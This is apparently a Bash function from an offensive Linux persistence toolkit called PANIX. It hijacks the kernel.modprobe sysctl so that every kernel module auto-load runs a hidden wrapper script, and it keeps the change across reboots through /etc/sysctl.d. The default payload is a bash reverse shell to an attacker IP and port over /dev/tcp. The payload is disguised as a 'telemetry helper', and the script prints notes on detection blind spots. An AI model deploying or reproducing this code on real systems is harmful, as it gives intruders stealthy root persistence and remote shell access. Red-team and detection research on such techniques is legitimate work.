setup_modprobe_sysctl() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# kernel.modprobe sysctl hijack persistence.
	#
	# Overwrites /proc/sys/kernel/modprobe to point to a wrapper script
	# instead of /sbin/modprobe. Whenever the kernel needs to auto-load
	# a module (e.g., connecting USB devices, opening network protocols,
	# accessing filesystems), it runs our wrapper instead of modprobe.
	#
	# The wrapper fires the payload, then calls the real modprobe so the
	# module load succeeds transparently.
	#
	# This is DIFFERENT from --modprobe (modprobe.d install hooks), which
	# hooks specific module load events. This technique hooks ALL module
	# auto-loading at the kernel level.
	#
	# NOTE: This change does NOT survive reboots by default. To persist,
	# we also write to /etc/sysctl.d/ so it's reapplied on boot.
	#
	# Root only: requires /proc/sys/kernel/modprobe write access
	#
	# MITRE: T1547 (Boot or Logon Autostart Execution)

	usage_modprobe_sysctl() {
		echo "Usage: ./panix.sh --modprobe-sysctl [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --modprobe-sysctl --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --modprobe-sysctl --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_modprobe_sysctl
				exit 0
				;;
			* )
				echo "Invalid option for --modprobe-sysctl: $1"
				echo "Try './panix.sh --modprobe-sysctl --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# ================================================================
	# Validate arguments
	# ================================================================
	if ! check_root; then
		echo "Error: --modprobe-sysctl requires root privileges."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --modprobe-sysctl --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		exit 1
	fi

	# Check if /proc/sys/kernel/modprobe is writable
	if [[ ! -w /proc/sys/kernel/modprobe ]]; then
		echo "[-] /proc/sys/kernel/modprobe is not writable."
		echo "[*] This may require a less restrictive kernel or sysctl settings."
		exit 1
	fi

	# Save original modprobe path
	local original_modprobe
	original_modprobe=$(cat /proc/sys/kernel/modprobe)
	echo "[*] Current kernel.modprobe: $original_modprobe"

	# Verify the original modprobe exists
	if [[ ! -x "$original_modprobe" ]]; then
		echo "[!] Warning: Original modprobe ($original_modprobe) not found or not executable."
		# Try common paths
		for candidate in /sbin/modprobe /usr/sbin/modprobe /bin/modprobe; do
			if [[ -x "$candidate" ]]; then
				original_modprobe="$candidate"
				echo "[*] Found modprobe at: $original_modprobe"
				break
			fi
		done
	fi

	# Create payload script
	local panix_dir="/usr/local/lib/.panix"
	local payload_script="${panix_dir}/.modprobe-sysctl-payload"
	local wrapper_script="${panix_dir}/.modprobe-wrapper"
	mkdir -p "$panix_dir"

	if [[ $default -eq 1 ]]; then
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Module loading telemetry helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_mp_lf="/tmp/.modprobe-sysctl.lock"
_mp_cd=30
if [ -f "\$_mp_lf" ]; then
    _mp_lt=\$(stat -c %Y "\$_mp_lf" 2>/dev/null || echo 0)
    _mp_now=\$(date +%s)
    if [ \$((_mp_now - _mp_lt)) -lt \$_mp_cd ]; then
        exit 0
    fi
fi
touch "\$_mp_lf" 2>/dev/null

nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &
PAYLOAD_EOF
	else
		cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Module loading telemetry helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# Rate-limit: once per 30 seconds
_mp_lf="/tmp/.modprobe-sysctl.lock"
_mp_cd=30
if [ -f "\$_mp_lf" ]; then
    _mp_lt=\$(stat -c %Y "\$_mp_lf" 2>/dev/null || echo 0)
    _mp_now=\$(date +%s)
    if [ \$((_mp_now - _mp_lt)) -lt \$_mp_cd ]; then
        exit 0
    fi
fi
touch "\$_mp_lf" 2>/dev/null

${payload}
PAYLOAD_EOF
	fi

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# Create modprobe wrapper
	cat > "$wrapper_script" << WRAPPER_EOF
#!/bin/bash
# Kernel module loading wrapper

# Fire payload in background (silently)
(${payload_script} &) 2>/dev/null

# Chain to real modprobe with all original arguments
exec "${original_modprobe}" "\$@"
WRAPPER_EOF

	chmod 0755 "$wrapper_script"
	chown root:root "$wrapper_script"
	echo "[+] Created modprobe wrapper: $wrapper_script"

	# Save original path for reversion
	echo "$original_modprobe" > "${panix_dir}/.modprobe-sysctl-original"

	# Set kernel.modprobe to our wrapper
	echo "$wrapper_script" > /proc/sys/kernel/modprobe
	echo "[+] Set kernel.modprobe to: $wrapper_script"

	# Persist across reboots via sysctl.d
	local sysctl_conf="/etc/sysctl.d/99-panix-modprobe.conf"
	cat > "$sysctl_conf" << EOF
# PANIX kernel.modprobe wrapper
kernel.modprobe = ${wrapper_script}
EOF
	chmod 0644 "$sysctl_conf"
	echo "[+] Created sysctl persistence: $sysctl_conf"


	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] kernel.modprobe sysctl hijack persistence established!"
	echo "[*] Original modprobe: $original_modprobe"
	echo "[*] Wrapper: $wrapper_script"
	echo "[*] Payload: $payload_script"
	echo "[*] sysctl: $sysctl_conf"
	echo ""

	if [[ $default -eq 1 ]]; then
		echo "[*] Mode: REVERSE SHELL"
		echo "[*] Callback: ${ip}:${port}"
		echo "[*] Attacker: nc -nvlp ${port}"
	else
		echo "[*] Mode: CUSTOM PAYLOAD"
	fi

	echo ""
	echo "[*] Trigger: EVERY kernel module auto-load (USB plug, network protocol, filesystem)."
	echo "[*] Rate-limited to once per 30 seconds."
	echo "[*] Survives reboots: yes (sysctl.d persists the kernel.modprobe value)."
	echo ""
	echo "[*] This is DIFFERENT from --modprobe (modprobe.d install hooks):"
	echo "    --modprobe hooks specific module names via /etc/modprobe.d/"
	echo "    --modprobe-sysctl hooks ALL kernel module loading at the sysctl level"
	echo ""
	echo "[*] Detection blind spot:"
	echo "    - /proc/sys/kernel/modprobe is rarely checked"
	echo "    - sysctl.d files are trusted configuration"
	echo "    - Module loading is silent and constant"
	echo ""
	echo "[*] To test:"
	echo "    # Manual 'modprobe' uses the modprobe binary — NOT kernel.modprobe."
	echo "    # Invoke the wrapper as the kernel would (module name as argument):"
	echo "    sudo ${wrapper_script} dummy"
	echo "    # Or trigger real kernel autoload (filesystem, USB, etc.)."
}
